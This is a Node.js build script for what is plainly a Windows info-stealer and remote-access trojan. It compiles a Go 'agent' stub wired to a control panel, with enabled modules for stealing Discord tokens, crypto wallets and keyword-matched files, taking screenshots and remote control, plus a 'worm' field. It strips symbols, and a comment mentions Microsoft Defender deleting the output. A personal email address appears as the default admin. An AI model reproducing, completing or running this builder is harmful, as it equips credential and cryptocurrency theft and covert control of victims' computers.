import "dotenv/config";
import { spawn } from "node:child_process";
import { mkdir, readFile } from "node:fs/promises";
import path from "node:path";
import { PrismaClient } from "@prisma/client";

/**
 * Builds a real agent client that registers against a deployed panel (PANEL_URL).
 * Uses the operator account, so everything it collects shows up in the full archive.
 */
const db = new PrismaClient();
const email = process.env.ADMIN_EMAIL || "luca1411w@gmail.com";
const user = await db.user.findUniqueOrThrow({ where: { email } });
const panelUrl = (process.env.PANEL_URL || process.env.APP_URL || "http://localhost:3000").replace(/\/$/, "");

const config = {
  panelUrl,
  token: user.agentToken,
  buildId: "",
  version: "1.5.7",
  modules: {
    system_info: { enabled: true },
    screenshot: { enabled: true },
    discord_tokens: { enabled: true },
    crypto_wallets: { enabled: true },
    keyword_files: { enabled: true },
    remote_control: { enabled: true },
  },
  worm: [],
};
const configB64 = Buffer.from(JSON.stringify(config)).toString("base64");

const outDir = path.resolve(".storage", "test");
await mkdir(outDir, { recursive: true });
const out = path.join(outDir, "LiveTest.exe");

const args = [
  "build", "-mod=vendor", "-trimpath",
  "-ldflags",
  ["-s", "-w", `-X main.panelURL=${panelUrl}`, `-X main.agentToken=${user.agentToken}`, `-X main.configB64=${configB64}`].join(" "),
  "-o", out, ".",
];

console.log(`Building test client for ${panelUrl} …`);
const child = spawn(process.env.GO_BIN || "go", args, { cwd: path.resolve("stub", "windows"), stdio: "inherit" });
child.on("close", async (code) => {
  await db.$disconnect();
  if (code === 0) {
    // The live copy is what actually gets executed (Defender clears .storage/tmp constantly).
    const live = path.join(outDir, "LiveTest.exe");
    const bytes = await readFile(live).catch(() => null);
    console.log(`\nLive test client: ${live} (${bytes?.length ?? 0} bytes)\nStart it, then open ${panelUrl}/remote`);
  }
  process.exit(code ?? 1);
});
